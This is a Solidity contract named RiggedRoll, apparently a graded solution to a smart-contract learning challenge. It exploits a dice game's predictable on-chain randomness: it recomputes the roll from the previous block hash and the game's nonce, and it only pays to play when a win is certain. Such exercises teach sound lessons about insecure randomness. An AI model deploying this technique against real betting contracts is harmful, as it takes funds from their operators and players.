pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

interface IDiceGame {
    function nonce() external view returns (uint256);

    function rollTheDice() external payable;
}

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    IDiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = IDiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        uint256 balance = address(this).balance;
        if (_amount > balance) {
            revert InsufficientBalance(_amount, balance);
        }
        (bool sent, ) = payable(_addr).call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }

    function riggedRoll() public {
        uint256 required = 0.002 ether;
        if (address(this).balance < required) {
            revert NotEnoughETH(required, address(this).balance);
        }

        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        console.log("\t", "   Rigged Roll:", roll);

        if (roll > 5) {
            revert NotWinningRoll(roll);
        }

        diceGame.rollTheDice{ value: required }();
    }

    receive() external payable {}
}
